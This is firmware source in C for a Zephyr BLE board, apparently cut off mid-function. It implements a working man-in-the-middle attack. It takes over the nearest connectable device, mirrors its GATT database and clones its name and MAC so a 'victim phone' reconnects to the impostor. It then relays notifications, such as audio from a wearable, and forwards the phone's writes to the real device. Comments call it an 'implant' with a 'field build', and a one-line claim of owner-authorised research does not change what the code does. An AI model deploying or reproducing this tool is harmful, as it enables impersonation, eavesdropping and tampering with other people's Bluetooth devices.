/*
 * Generic BLE GATT-proxy MITM (XIAO nRF52840, Zephyr).
 * PHASE 1: generic occupy + full GATT discovery.
 * PHASE 2: dynamically mirror the discovered GATT + clone the target's identity
 *          (name + MAC) and advertise the clone, so a phone sees an identical
 *          device. (Relay of notifications/reads/writes = phases 3-4.)
 *
 * Device-agnostic: targets any connectable device advertising a 128-bit (vendor)
 * service. Works only on devices whose GATT is not encrypted/bonded.
 *
 * Authorised research on the owner's own devices.
 */
#include <zephyr/kernel.h>
#include <zephyr/device.h>
#include <string.h>
#include <zephyr/drivers/gpio.h>
#include <zephyr/drivers/uart.h>
#include <zephyr/sys/reboot.h>
#include <zephyr/bluetooth/bluetooth.h>
#include <zephyr/bluetooth/conn.h>
#include <zephyr/bluetooth/uuid.h>
#include <zephyr/bluetooth/gatt.h>
#include <zephyr/bluetooth/att.h>
#include <zephyr/logging/log.h>
#include <hal/nrf_power.h>

LOG_MODULE_REGISTER(bugged_out_mitm, LOG_LEVEL_INF);

#define MAX_SVCS   16
#define MAX_CHARS  48
#define MAX_ATTRS  (MAX_SVCS + MAX_CHARS * 3)

#define CACHE_LEN 64
struct disc_char {
	struct bt_uuid_128 uuid;   /* 16- or 128-bit (type field distinguishes) */
	uint16_t value_handle;     /* on the TARGET */
	uint8_t  properties;
	const struct bt_gatt_attr *mirror_value;  /* our mirrored value attr */
	/* phase 4: value pre-read from the target so the mirror serves real bytes */
	uint8_t  cache[CACHE_LEN];
	uint16_t cache_len;
	bool     cache_valid;
};
struct disc_svc {
	struct bt_uuid_128 uuid;
	uint16_t start_handle;
	uint16_t end_handle;
};
static struct disc_svc svcs[MAX_SVCS];
static struct disc_char chars[MAX_CHARS];
static int n_svcs, n_chars;

/* Persistent UUID objects for the mirror's service/characteristic/CCC
 * declarations. The BT_UUID_GATT_* macros expand to compound literals with
 * AUTOMATIC storage; stored in attr_pool they dangle once build_mirror() returns
 * (registration succeeds, but a later-connecting central reads garbage declaration
 * UUIDs and discovers 0 services). These file-scope statics live forever. */
static const struct bt_uuid_16 u_primary = BT_UUID_INIT_16(BT_UUID_GATT_PRIMARY_VAL);
static const struct bt_uuid_16 u_chrc    = BT_UUID_INIT_16(BT_UUID_GATT_CHRC_VAL);
static const struct bt_uuid_16 u_ccc     = BT_UUID_INIT_16(BT_UUID_GATT_CCC_VAL);

/* runtime (dynamic) mirror GATT pools */
static struct bt_gatt_attr attr_pool[MAX_ATTRS];
static struct bt_gatt_chrc chrc_pool[MAX_CHARS];
static struct _bt_gatt_ccc ccc_pool[MAX_CHARS];
static struct bt_gatt_service svc_pool[MAX_SVCS];
static bool mirror_built;
static int mirror_attrs, mirror_ok, mirror_fail;

/* target identity captured from its advert (for cloning) */
static bt_addr_le_t target_addr;
static char target_name[32];
static uint8_t adv_svc_uuid[16];
static uint8_t target_adv_uuid[16];   /* the 128-bit UUID the target advertises */

#define IMPOSTOR_ID 1
static uint8_t impostor_id = BT_ID_DEFAULT;

static const struct gpio_dt_spec led_r = GPIO_DT_SPEC_GET(DT_ALIAS(led0), gpios);
static const struct gpio_dt_spec led_g = GPIO_DT_SPEC_GET(DT_ALIAS(led1), gpios);
static const struct gpio_dt_spec led_b = GPIO_DT_SPEC_GET(DT_ALIAS(led2), gpios);
static void led_set(bool r, bool g, bool b)
{ gpio_pin_set_dt(&led_r, r); gpio_pin_set_dt(&led_g, g); gpio_pin_set_dt(&led_b, b); }

static struct bt_conn *target_conn;   /* central link to the real device */
static struct bt_conn *phone_conn;    /* the victim phone on our clone */

/* ===== hands-free reflash: 1200bps-touch ===== */
#define ADAFRUIT_UF2_MAGIC 0x57
static void bootloader_touch_thread(void)
{
	const struct device *cdc = DEVICE_DT_GET(DT_CHOSEN(zephyr_console));
	if (!device_is_ready(cdc)) return;
	while (1) {
		uint32_t baud = 0;
		if (uart_line_ctrl_get(cdc, UART_LINE_CTRL_BAUD_RATE, &baud) == 0 && baud == 1200) {
			LOG_INF("1200bps touch: rebooting into UF2 bootloader");
			k_sleep(K_MSEC(50));
			nrf_power_gpregret_set(NRF_POWER, 0, ADAFRUIT_UF2_MAGIC);
			sys_reboot(SYS_REBOOT_COLD);
		}
		k_sleep(K_MSEC(200));
	}
}
K_THREAD_DEFINE(btldr_tid, 768, bootloader_touch_thread, NULL, NULL, NULL, 7, 0, 0);

/* =====================================================================
 * PHASE 2: dynamic mirror of the discovered GATT
 * ===================================================================== */
static void dump_local_gatt(void);

/* phase 4: serve the value we pre-read from the target at connect time, so a
 * central reading the clone sees the real bytes (e.g. audioCodec = [21]). */
static ssize_t mirror_read(struct bt_conn *conn, const struct bt_gatt_attr *attr,
			   void *buf, uint16_t len, uint16_t offset)
{
	struct disc_char *c = attr->user_data;
	if (c && c->cache_valid)
		return bt_gatt_attr_read(conn, attr, buf, len, offset, c->cache, c->cache_len);
	return bt_gatt_attr_read(conn, attr, buf, len, offset, NULL, 0);
}

/* phase 4: forward a phone's write straight through to the real target. We ACK
 * the phone regardless (a transparent proxy), and push the bytes onward. Writes
 * without response are copied synchronously by the stack, so the transient ATT
 * buffer is safe; a with-response write needs a persistent copy + one-outstanding
 * guard, so it falls back to WWR while another is in flight. Codec-agnostic. */
static struct bt_gatt_write_params fwd_wp;
static uint8_t fwd_buf[CACHE_LEN];
static bool fwd_busy;
static uint32_t fwd_writes, fwd_wr_err;
static void fwd_write_cb(struct bt_conn *conn, uint8_t err, struct bt_gatt_write_params *params)
{
	ARG_UNUSED(conn); ARG_UNUSED(params);
	fwd_busy = false;
	if (err) { fwd_wr_err++; LOG_WRN("fwd write to target err %u", err); }
}
/* phase 4 proof: after forwarding a phone's write, re-read that characteristic
 * FROM THE REAL TARGET and log it, so there is airtight evidence the write
 * crossed the man-in-the-middle and the real device honoured it. */
static struct bt_gatt_read_params verify_rp;
static uint16_t verify_handle;
static uint8_t verify_read_cb(struct bt_conn *conn, uint8_t err,
			      struct bt_gatt_read_params *params,
			      const void *data, uint16_t length)
{
	ARG_UNUSED(conn); ARG_UNUSED(params);
	if (data && length) {
		char hex[2 * 16 + 1] = {0};
		uint16_t n = length < 16 ? length : 16;
		for (uint16_t i = 0; i < n; i++)
			sprintf(hex + 2 * i, "%02x", ((const uint8_t *)data)[i]);
		LOG_INF("write-forward VERIFIED: target h=0x%04x now reads 0x%s (len=%u)",
			verify_handle, hex, length);
		return BT_GATT_ITER_CONTINUE;
	}
	if (err) LOG_WRN("write-forward verify read h=0x%04x err %u", verify_handle, err);
	return BT_GATT_ITER_STOP;
}
static void verify_work_handler(struct k_work *work)
{
	ARG_UNUSED(work);
	if (!target_conn || !verify_handle) return;
	memset(&verify_rp, 0, sizeof(verify_rp));
	verify_rp.func = verify_read_cb;
	verify_rp.handle_count = 1;
	verify_rp.single.handle = verify_handle;
	verify_rp.single.offset = 0;
	int e = bt_gatt_read(target_conn, &verify_rp);
	if (e) LOG_WRN("write-forward verify read start h=0x%04x failed (%d)", verify_handle, e);
}
static K_WORK_DEFINE(verify_work, verify_work_handler);

static ssize_t mirror_write(struct bt_conn *conn, const struct bt_gatt_attr *attr,
			    const void *buf, uint16_t len, uint16_t offset, uint8_t flags)
{
	ARG_UNUSED(conn); ARG_UNUSED(flags);
	struct disc_char *c = attr->user_data;
	if (offset != 0) return BT_GATT_ERR(BT_ATT_ERR_INVALID_OFFSET);
	if (!target_conn || !c) return len;   /* nothing to forward to; still ACK the phone */

	int err;
	if (c->properties & BT_GATT_CHRC_WRITE_WITHOUT_RESP) {
		err = bt_gatt_write_without_response(target_conn, c->value_handle, buf, len, false);
	} else if (!fwd_busy && len <= sizeof(fwd_buf)) {
		fwd_busy = true;
		memcpy(fwd_buf, buf, len);            /* must outlive the with-response write */
		fwd_wp.func = fwd_write_cb;
		fwd_wp.handle = c->value_handle;
		fwd_wp.offset = 0;
		fwd_wp.data = fwd_buf;
		fwd_wp.length = len;
		err = bt_gatt_write(target_conn, &fwd_wp);
		if (err) fwd_busy = false;
	} else {
		err = bt_gatt_write_without_response(target_conn, c->value_handle, buf, len, false);
	}
	if (err) { fwd_wr_err++; LOG_WRN("fwd write h=0x%04x failed (%d)", c->value_handle, err); }
	else {
		fwd_writes++;
		verify_handle = c->value_handle;   /* prove it landed on the real device */
		k_work_submit(&verify_work);
	}
	return len;   /* transparent proxy: always ACK the phone */
}
static void mirror_ccc_changed(const struct bt_gatt_attr *attr, uint16_t value)
{
	LOG_INF("phone %s a mirrored characteristic",
		value ? "subscribed to" : "unsubscribed from");
}

/* =====================================================================
 * PHASE 3: relay the target's notifications straight through to the phone.
 * We subscribe to every notify/indicate characteristic on the real device and,
 * for each notification, forward the raw bytes on the matching mirror char.
 * Codec-agnostic: we never parse the payload, so it works for any device.
 * ===================================================================== */
struct relay_sub {
	struct bt_gatt_subscribe_params sp;
	struct bt_gatt_discover_params  dp;   /* auto CCC discovery scratch */
	int  char_idx;                        /* index into chars[] */
};
static struct relay_sub subs[MAX_CHARS];
static int n_subs;
static uint32_t relay_fwd, relay_drop;

static uint32_t relay_rx;
static uint8_t relay_notify_cb(struct bt_conn *conn, struct bt_gatt_subscribe_params *params,
			       const void *data, uint16_t length)
{
	if (!data) {                      /* target cleared the subscription */
		return BT_GATT_ITER_STOP;
	}
	struct relay_sub *rs = CONTAINER_OF(params, struct relay_sub, sp);
	struct disc_char *c = &chars[rs->char_idx];
	relay_rx++;
	if ((relay_rx % 50) == 1) {
		LOG_INF("relay rx #%u from target h=0x%04x len=%u (phone=%s)",
			relay_rx, params->value_handle, length, phone_conn ? "yes" : "no");
	}
	if (phone_conn && c->mirror_value) {
		int err = bt_gatt_notify(phone_conn, c->mirror_value, data, length);
		if (err) {
			relay_drop++;
			if ((relay_drop % 50) == 1)
				LOG_WRN("relay fwd err %d (h=0x%04x)", err, params->value_handle);
		} else {
			relay_fwd++;
		}
	}
	return BT_GATT_ITER_CONTINUE;
}

/* ATT allows one outstanding request per link, and each subscribe triggers a CCC
 * auto-discovery + write, so we subscribe SEQUENTIALLY: the next only after the
 * previous CCC write completes (firing all at once gives -ENOMEM). */
static int relay_cand[MAX_CHARS];   /* char indices to subscribe, in order */
static int n_cand, sub_cursor;

static void relay_subscribe_next(struct bt_conn *conn);

static void relay_subscribed_cb(struct bt_conn *conn, uint8_t err,
				struct bt_gatt_subscribe_params *params)
{
	struct relay_sub *rs = CONTAINER_OF(params, struct relay_sub, sp);
	if (err) {
		LOG_WRN("relay: CCC write char[%d] h=0x%04x failed (%d)",
			rs->char_idx, params->value_handle, err);
	} else {
		LOG_INF("relay: active on target h=0x%04x", params->value_handle);
		n_subs++;
	}
	sub_cursor++;
	relay_subscribe_next(conn);
}

static void relay_subscribe_next(struct bt_conn *conn)
{
	while (sub_cursor < n_cand) {
		int c = relay_cand[sub_cursor];
		struct relay_sub *rs = &subs[sub_cursor];
		memset(rs, 0, sizeof(*rs));
		rs->char_idx = c;
		rs->sp.notify = relay_notify_cb;
		rs->sp.subscribe = relay_subscribed_cb;
		rs->sp.value_handle = chars[c].value_handle;
		rs->sp.ccc_handle = 0;                  /* 0 + disc_params => auto-discover */
		rs->sp.end_handle = 0xffff;
		rs->sp.disc_params = &rs->dp;
		rs->sp.value = (chars[c].properties & BT_GATT_CHRC_INDICATE)
				? BT_GATT_CCC_INDICATE : BT_GATT_CCC_NOTIFY;
		int err = bt_gatt_subscribe(conn, &rs->sp);
		if (!err || err == -EALREADY) {
			return;   /* wait for relay_subscribed_cb to advance the cursor */
		}
		LOG_WRN("relay: subscribe char[%d] h=0x%04x failed (%d); skipping",
			c, chars[c].value_handle, err);
		sub_cursor++;     /* synchronous failure: try the next one */
	}
	LOG_INF("relay: %d/%d target subscriptions active", n_subs, n_cand);
}

static void relay_subscribe(struct bt_conn *conn)
{
	n_subs = 0; relay_fwd = 0; relay_drop = 0; relay_rx = 0;
	n_cand = 0; sub_cursor = 0;
	for (int c = 0; c < n_chars && n_cand < MAX_CHARS; c++) {
		uint8_t pr = chars[c].properties;
		if (!(pr & (BT_GATT_CHRC_NOTIFY | BT_GATT_CHRC_INDICATE))) continue;
		if (!chars[c].mirror_value) continue;   /* skipped (standard) service */
		relay_cand[n_cand++] = c;
	}
	LOG_INF("relay: %d notify chars to subscribe (sequential)", n_cand);
	relay_subscribe_next(conn);
}

/* =====================================================================
 * PHASE 4: pre-read every readable characteristic on the target and cache it,
 * so the mirror serves real values. ATT allows one outstanding request per link,
 * so we read SEQUENTIALLY (next read only in the previous read's completion), and
 * only once all reads are done do we kick off the phase-3 subscriptions.
 * ===================================================================== */
static struct bt_gatt_read_params cache_rp;
static int cache_cand[MAX_CHARS], n_cache_cand, cache_cursor;
static uint32_t n_cached;
static void cache_read_next(struct bt_conn *conn);

static uint8_t cache_read_cb(struct bt_conn *conn, uint8_t err,
			     struct bt_gatt_read_params *params,
			     const void *data, uint16_t length)
{
	ARG_UNUSED(params);
	struct disc_char *dc = &chars[cache_cand[cache_cursor]];
	if (data) {                                   /* a value chunk: accumulate */
		uint16_t room = sizeof(dc->cache) - dc->cache_len;
		uint16_t n = MIN(length, room);
		memcpy(dc->cache + dc->cache_len, data, n);
		dc->cache_len += n;
		return BT_GATT_ITER_CONTINUE;
	}
	/* data == NULL: this read is complete */
	if (err) {
		LOG_WRN("cache read h=0x%04x err %u", dc->value_handle, err);
	} else {
		dc->cache_valid = true;
		n_cached++;
		LOG_INF("cached h=0x%04x len=%u", dc->value_handle, dc->cache_len);
	}
	cache_cursor++;
	cache_read_next(conn);
	return BT_GATT_ITER_STOP;
}

static void cache_read_next(struct bt_conn *conn)
{
	while (cache_cursor < n_cache_cand) {
		struct disc_char *dc = &chars[cache_cand[cache_cursor]];
		dc->cache_len = 0; dc->cache_valid = false;
		memset(&cache_rp, 0, sizeof(cache_rp));
		cache_rp.func = cache_read_cb;
		cache_rp.handle_count = 1;
		cache_rp.single.handle = dc->value_handle;
		cache_rp.single.offset = 0;
		int err = bt_gatt_read(conn, &cache_rp);
		if (!err) return;                    /* wait for cache_read_cb */
		LOG_WRN("cache read start h=0x%04x failed (%d); skipping", dc->value_handle, err);
		cache_cursor++;
	}
	LOG_INF("phase 4: cached %u/%d readable chars", n_cached, n_cache_cand);
	if (conn) relay_subscribe(conn);             /* now pull the target's notifications */
}

static void cache_reads(struct bt_conn *conn)
{
	n_cache_cand = 0; cache_cursor = 0; n_cached = 0;
	for (int c = 0; c < n_chars && n_cache_cand < MAX_CHARS; c++) {
		if (!(chars[c].properties & BT_GATT_CHRC_READ)) continue;
		if (!chars[c].mirror_value) continue;   /* skipped (standard) service */
		chars[c].cache_valid = false; chars[c].cache_len = 0;
		cache_cand[n_cache_cand++] = c;
	}
	LOG_INF("phase 4: reading %d readable chars from target (sequential)", n_cache_cand);
	cache_read_next(conn);
}

static bool is_std_service(const struct bt_uuid *u)
{
	if (u->type != BT_UUID_TYPE_16) return false;
	uint16_t v = BT_UUID_16(u)->val;
	return (v == 0x1800 || v == 0x1801);   /* GAP + GATT: Zephyr provides these */
}

static void build_mirror(void)
{
	int ai = 0, ci = 0;
	adv_svc_uuid[0] = 0; adv_svc_uuid[1] = 0;

	for (int s = 0; s < n_svcs; s++) {
		struct bt_uuid *suuid = &svcs[s].uuid.uuid;
		if (is_std_service(suuid)) continue;

		int svc_start = ai;
		/* remember the first 128-bit service UUID for the advert */
		if (adv_svc_uuid[0] == 0 && adv_svc_uuid[1] == 0 && suuid->type == BT_UUID_TYPE_128) {
			memcpy(adv_svc_uuid, svcs[s].uuid.val, 16);
		}
		/* primary service declaration */
		attr_pool[ai++] = (struct bt_gatt_attr){
			.uuid = (const struct bt_uuid *)&u_primary, .perm = BT_GATT_PERM_READ,
			.read = bt_gatt_attr_read_service, .user_data = suuid,
		};
		/* characteristics whose value handle falls in this service's range */
		for (int c = 0; c < n_chars && ai + 3 <= MAX_ATTRS && ci < MAX_CHARS; c++) {
			if (chars[c].value_handle <= svcs[s].start_handle ||
			    chars[c].value_handle > svcs[s].end_handle) {
				continue;
			}
			uint8_t pr = chars[c].properties;
			chrc_pool[ci] = (struct bt_gatt_chrc){
				.uuid = &chars[c].uuid.uuid, .value_handle = 0, .properties = pr,
			};
			attr_pool[ai++] = (struct bt_gatt_attr){
				.uuid = (const struct bt_uuid *)&u_chrc, .perm = BT_GATT_PERM_READ,
				.read = bt_gatt_attr_read_chrc, .user_data = &chrc_pool[ci],
			};
			uint16_t perm = 0;
			if (pr & BT_GATT_CHRC_READ) perm |= BT_GATT_PERM_READ;
			if (pr & (BT_GATT_CHRC_WRITE | BT_GATT_CHRC_WRITE_WITHOUT_RESP))
				perm |= BT_GATT_PERM_WRITE;
			int val_idx = ai;
			attr_pool[ai++] = (struct bt_gatt_attr){
				.uuid = &chars[c].uuid.uuid, .perm = perm,
				.read = mirror_read, .write = mirror_write, .user_data = &chars[c],
			};
			chars[c].mirror_value = &attr_pool[val_idx];
			if (pr & (BT_GATT_CHRC_NOTIFY | BT_GATT_CHRC_INDICATE)) {
				memset(&ccc_pool[ci], 0, sizeof(ccc_pool[ci]));
				ccc_pool[ci].cfg_changed = mirror_ccc_changed;
				attr_pool[ai++] = (struct bt_gatt_attr){
					.uuid = (const struct bt_uuid *)&u_ccc,
					.perm = BT_GATT_PERM_READ | BT_GATT_PERM_WRITE,
					.read = bt_gatt_attr_read_ccc,
					.write = bt_gatt_attr_write_ccc,
					.user_data = &ccc_pool[ci],
				};
			}
			ci++;
		}
		int count = ai - svc_start;
		svc_pool[s].attrs = &attr_pool[svc_start];
		svc_pool[s].attr_count = count;
		int err = bt_gatt_service_register(&svc_pool[s]);
		if (err) {
			LOG_WRN("mirror service %d register failed (%d)", s, err);
			mirror_fail++;
		} else {
			mirror_ok++;
		}
	}
	/* fix up each chrc value_handle to its value attr's assigned handle */
	for (int i = 0; i < ai; i++) {
		if (attr_pool[i].read == bt_gatt_attr_read_chrc && i + 1 < ai) {
			struct bt_gatt_chrc *ch = attr_pool[i].user_data;
			ch->value_handle = attr_pool[i + 1].handle;
		}
	}
	mirror_attrs = ai;
	mirror_built = true;
	LOG_INF("mirror built: %d attrs, %d svcs ok, %d failed (%d chars)",
		ai, mirror_ok, mirror_fail, ci);
	dump_local_gatt();
}

/* DIAG: walk our own local GATT DB, exactly what a connecting central reads, and
 * log every attribute's assigned handle + UUID. Proves (client-independent) that
 * the mirror is really in the servable database with valid handles. */
static uint8_t dump_cb(const struct bt_gatt_attr *attr, uint16_t handle, void *ud)
{
	int *n = ud;
	(*n)++;
	char us[BT_UUID_STR_LEN];
	bt_uuid_to_str(attr->uuid, us, sizeof(us));
	LOG_INF("  DB handle 0x%04x uuid %s perm 0x%02x", handle, us, attr->perm);
	return BT_GATT_ITER_CONTINUE;
}
static void dump_local_gatt(void)
{
	int n = 0;
	LOG_INF("=== local GATT DB dump (what a central will read) ===");
	bt_gatt_foreach_attr(0x0001, 0xffff, dump_cb, &n);
	LOG_INF("=== local GATT DB: %d attributes total ===", n);

	/* also dump the relay subscription table: which TARGET handles we subscribed
	 * to, the auto-discovered CCC handle, and the char UUID (identifies audioData) */
	LOG_INF("=== relay subs (%d) ===", n_cand);
	for (int i = 0; i < n_cand; i++) {
		struct disc_char *c = &chars[subs[i].char_idx];
		char us[BT_UUID_STR_LEN];
		bt_uuid_to_str(&c->uuid.uuid, us, sizeof(us));
		LOG_INF("  sub[%d] target val=0x%04x ccc=0x%04x props=0x%02x uuid %s",
			i, subs[i].sp.value_handle, subs[i].sp.ccc_handle,
			c->properties, us);
	}
}

/* DIAG: set to 1 to clone a RANDOM address instead of the target MAC (useful to
 * sidestep a host's stale MAC-keyed GATT cache when verifying the mirror). 0 =
 * production: clone the real target MAC so the victim phone auto-reconnects.
 * Default 1 (bench/verify). Override at build time with
 * `west build -- -DDIAG_RANDOM_CLONE=0` for the field build. */
#ifndef DIAG_RANDOM_CLONE
#define DIAG_RANDOM_CLONE 0
#endif

/* clone the target's address onto the impostor identity */
static void clone_addr(void)
{
	bt_le_adv_stop();
#if DIAG_RANDOM_CLONE
	int e = bt_id_reset(IMPOSTOR_ID, NULL, NULL);   /* fresh random address */
#else
	int e = bt_id_reset(IMPOSTOR_ID, &target_addr, NULL);
#endif
	if (e >= 0) {
		impostor_id = IMPOSTOR_ID;
		char s[BT_ADDR_LE_STR_LEN];
		bt_addr_le_to_str(&target_addr, s, sizeof(s));
		LOG_INF("CLONED target address %s", s);
	} else {
		LOG_WRN("address clone failed (%d); keeping own address", e);
	}
}

static void start_clone_adv(void)
{
	static const uint8_t flags = BT_LE_AD_GENERAL | BT_LE_AD_NO_BREDR;
	struct bt_data ad[3];
	int n = 0;
	ad[n++] = (struct bt_data){ .type = BT_DATA_FLAGS, .data_len = 1, .data = &flags };
	if (target_name[0]) {
		ad[n++] = (struct bt_data){ .type = BT_DATA_NAME_COMPLETE,
			.data_len = strlen(target_name), .data = (const uint8_t *)target_name };
	}
	if (target_adv_uuid[0] || target_adv_uuid[1]) {
		ad[n++] = (struct bt_data){ .type = BT_DATA_UUID128_ALL,
			.data_len = 16, .data = target_adv_uuid };
	}
	struct bt_le_adv_param p = {
		.id = impostor_id,
		.options = BT_LE_ADV_OPT_CONNECTABLE | BT_LE_ADV_OPT_USE_IDENTITY,
		.interval_min = 0x0020, .interval_max = 0x0030,
	};
	int err = bt_le_adv_start(&p, ad, n, NULL, 0);
	if (err == -EALREADY) return;
	if (err) LOG_ERR("clone adv start failed (%d)", err);
	else LOG_INF("advertising CLONE '%s' (%d services mirrored)", target_name, n_svcs);
}

/* do the heavy mirror/clone/advertise off the discovery-callback context */
static void mirror_work_handler(struct k_work *work)
{
	ARG_UNUSED(work);
	if (!mirror_built) build_mirror();
	/* phase 4 reads the target's values first, then chains into the phase-3
	 * subscribe (both share the one-outstanding ATT link, so must be serial). */
	if (target_conn) cache_reads(target_conn);
	clone_addr();
	start_clone_adv();
}
static K_WORK_DELAYABLE_DEFINE(mirror_work, mirror_work_handler);

/* =====================================================================
 * GATT discovery of the occupied target
 * ===================================================================== */
static struct bt_gatt_discover_params disc;

static uint8_t disc_chars_cb(struct bt_conn *conn, const struct bt_gatt_attr *attr,
			     struct bt_gatt_discover_params *params)
{
	if (!attr) {
		LOG_INF("=== discovery complete: %d services, %d characteristics ===",
			n_svcs, n_chars);
		k_work_schedule(&mirror_work, K_MSEC(200));
		return BT_GATT_ITER_STOP;
	}
	const struct bt_gatt_chrc *chrc = attr->user_data;
	if (n_chars < MAX_CHARS) {
		struct disc_char *c = &chars[n_chars++];
		if (chrc->uuid->type == BT_UUID_TYPE_16)
			memcpy(&c->uuid, BT_UUID_16(chrc->uuid), sizeof(struct bt_uuid_16));
		else
			memcpy(&c->uuid, BT_UUID_128(chrc->uuid), sizeof(struct bt_uuid_128));
		c->value_handle = chrc->value_handle;
		c->properties = chrc->properties;
		c->mirror_value = NULL;
	}
	return BT_GATT_ITER_CONTINUE;
}

static void start_char_discovery(struct bt_conn *conn)
{
	disc.uuid = NULL; disc.type = BT_GATT_DISCOVER_CHARACTERISTIC;
	disc.start_handle = 0x0001; disc.end_handle = 0xffff; disc.func = disc_chars_cb;
	int err = bt_gatt_discover(conn, &disc);
	if (err) LOG_ERR("char discovery failed (%d)", err);
}

static uint8_t disc_svcs_cb(struct bt_conn *conn, const struct bt_gatt_attr *attr,
			    struct bt_gatt_discover_params *params)
{
	if (!attr) { start_char_discovery(conn); return BT_GATT_ITER_STOP; }
	const struct bt_gatt_service_val *sv = attr->user_data;
	if (n_svcs < MAX_SVCS) {
		struct disc_svc *s = &svcs[n_svcs++];
		if (sv->uuid->type == BT_UUID_TYPE_16)
			memcpy(&s->uuid, BT_UUID_16(sv->uuid), sizeof(struct bt_uuid_16));
		else
			memcpy(&s->uuid, BT_UUID_128(sv->uuid), sizeof(struct bt_uuid_128));
		s->start_handle = attr->handle; s->end_handle = sv->end_handle;
	}
	return BT_GATT_ITER_CONTINUE;
}

static void start_discovery(struct bt_conn *conn)
{
	n_svcs = 0; n_chars = 0; mirror_built = false;
	mirror_attrs = 0; mirror_ok = 0; mirror_fail = 0;
	n_subs = 0; relay_fwd = 0; relay_drop = 0; relay_rx = 0;
	n_cached = 0; fwd_writes = 0; fwd_wr_err = 0; fwd_busy = false;
	LOG_INF("discovering target GATT ...");
	disc.uuid = NULL; disc.type = BT_GATT_DISCOVER_PRIMARY;
	disc.start_handle = 0x0001; disc.end_handle = 0xffff; disc.func = disc_svcs_cb;
	int err = bt_gatt_discover(conn, &disc);
	if (err) LOG_ERR("primary discovery failed (%d)", err);
}

/* A Zephyr central does NOT auto-exchange ATT MTU; it stays at the 23-byte
 * default. The Omi (and many audio devices) size their notification fragments by
 * the negotiated MTU, so without this the audio producer never streams usefully.
 * Raise the MTU right after occupying the target, as a phone's stack would. */
static struct bt_gatt_exchange_params mtu_params;
static void mtu_cb(struct bt_conn *conn, uint8_t err, struct bt_gatt_exchange_params *params)
{
	LOG_INF("MTU exchange: err=%u, MTU now %u", err, bt_gatt_get_mtu(conn));
}

static void disc_work_handler(struct k_work *work)
{
	ARG_UNUSED(work);
	if (!target_conn) return;
	int e = bt_gatt_exchange_mtu(target_conn, (mtu_params.func = mtu_cb, &mtu_params));
	if (e && e != -EALREADY) LOG_WRN("MTU exchange start failed (%d)", e);
	start_discovery(target_conn);
}
static K_WORK_DELAYABLE_DEFINE(disc_work, disc_work_handler);

/* =====================================================================
 * Generic scan: pick the STRONGEST (nearest) connectable device advertising a
 * 128-bit vendor service. Strongest-RSSI = the device the implant sits next to,
 * which keeps it on the intended target rather than grabbing a random gadget.
 * ===================================================================== */
static volatile bool connecting;
static bt_addr_le_t best_addr;
static char best_name[32];
static uint8_t best_adv_uuid[16];   /* the 128-bit UUID the target actually advertises */
static int8_t best_rssi = -128;
static bool have_candidate;

struct parse_ctx { bool has_uuid; uint8_t uuid[16]; char name[32]; };
static bool adv_parse(struct bt_data *data, void *user_data)
{
	struct parse_ctx *p = user_data;
	if ((data->type == BT_DATA_UUID128_ALL || data->type == BT_DATA_UUID128_SOME) &&
	    data->data_len >= 16) {
		p->has_uuid = true;
		memcpy(p->uuid, data->data, 16);   /* first advertised 128-bit UUID */
	} else if (data->type == BT_DATA_NAME_COMPLETE || data->type == BT_DATA_NAME_SHORTENED) {
		size_t n = MIN(data->data_len, sizeof(p->name) - 1);
		memcpy(p->name, data->data, n); p->name[n] = '\0';
	}
	return true;
}

static void select_work_handler(struct k_work *work);
static K_WORK_DELAYABLE_DEFINE(select_work, select_work_handler);

static void scan_cb(const bt_addr_le_t *addr, int8_t rssi, uint8_t adv_type,
		    struct net_buf_simple *ad)
{
	if (connecting || target_conn) return;
	struct parse_ctx ctx = { 0 };
	bt_data_parse(ad, adv_parse, &ctx);

	/* the NAME often arrives in the scan response for our current best target */
	if (adv_type == BT_GAP_ADV_TYPE_SCAN_RSP) {
		if (have_candidate && ctx.name[0] &&
		    !bt_addr_le_cmp(addr, &best_addr) && !best_name[0]) {
			strncpy(best_name, ctx.name, sizeof(best_name) - 1);
			best_name[sizeof(best_name) - 1] = '\0';
		}
		return;
	}
	if (adv_type != BT_GAP_ADV_TYPE_ADV_IND && adv_type != BT_GAP_ADV_TYPE_ADV_DIRECT_IND)
		return;
	if (!ctx.has_uuid) return;

	if (!have_candidate) {
		have_candidate = true;
		k_work_schedule(&select_work, K_MSEC(2500)); /* settle, then pick strongest */
	}
	if (rssi > best_rssi) {
		best_rssi = rssi;
		bt_addr_le_copy(&best_addr, addr);
		memcpy(best_adv_uuid, ctx.uuid, 16);
		best_name[0] = '\0';
		if (ctx.name[0]) { strncpy(best_name, ctx.name, sizeof(best_name) - 1);
				   best_name[sizeof(best_name) - 1] = '\0'; }
	}
}

static void select_work_handler(struct k_work *work)
{
	ARG_UNUSED(work);
	if (connecting || target_conn || !have_candidate) return;
	connecting = true;
	bt_le_scan_stop();
	bt_addr_le_copy(&target_addr, &best_addr);
	memcpy(target_adv_uuid, best_adv_uuid, 16);
	strncpy(target_name, best_name, sizeof(target_name) - 1);
	target_name[sizeof(target_name) - 1] = '\0';

	char s[BT_ADDR_LE_STR_LEN]; bt_addr_le_to_str(&target_addr, s, sizeof(s));
	LOG_INF("strongest target: %s '%s' (rssi %d) - occupying", s, target_name, best_rssi);
	int err = bt_conn_le_create(&target_addr, BT_CONN_LE_CREATE_CONN,
				    BT_LE_CONN_PARAM_DEFAULT, &target_conn);
	if (err) {
		LOG_ERR("connect failed (%d); rescanning", err);
		connecting = false; have_candidate = false; best_rssi = -128;
		bt_le_scan_start(BT_LE_SCAN_ACTIVE, scan_cb);
	}
}

static void start_hunting(void)
{
	have_candidate = false; best_rssi = -128;
	int err = bt_le_scan_start(BT_LE_SCAN_ACTIVE, scan_cb);
	if (err && err != -EALREADY) LOG_ERR("scan start failed (%d)", err);
	else { LOG_INF("hunting for the strongest device with a 128-bit service ..."); led_set(false, true, false); }
}

/* =====================================================================
 * Connection callbacks
 * ===================================================================== */
static void connected(struct bt_conn *conn, uint8_t err)
{
	struct bt_conn_info info; bt_conn_get_info(conn, &info);
	if (err) {
		LOG_WRN("connection failed (%d)", err);
		if (conn == target_conn) { bt_conn_unref(target_conn); target_conn = NULL; }
		connecting = false; start_hunting(); return;
	}
	if (info.role == BT_CONN_ROLE_CENTRAL) {
		if (!target_conn) target_conn = bt_conn_ref(conn);
		connecting = false;
		LOG_INF("OCCUPIED target (off-air to its app)");
		led_set(true, false, false);
		k_work_schedule(&disc_work, K_MSEC(1500));
	} else {
		phone_conn = bt_conn_ref(conn);
		LOG_INF("PHONE connected to the clone");
		led_set(false, false, true);
	}
}

static void disconnected(struct bt_conn *conn, uint8_t reason)
{
	if (conn == target_conn) {
		LOG_INF("lost target (%d); re-hunting", reason);
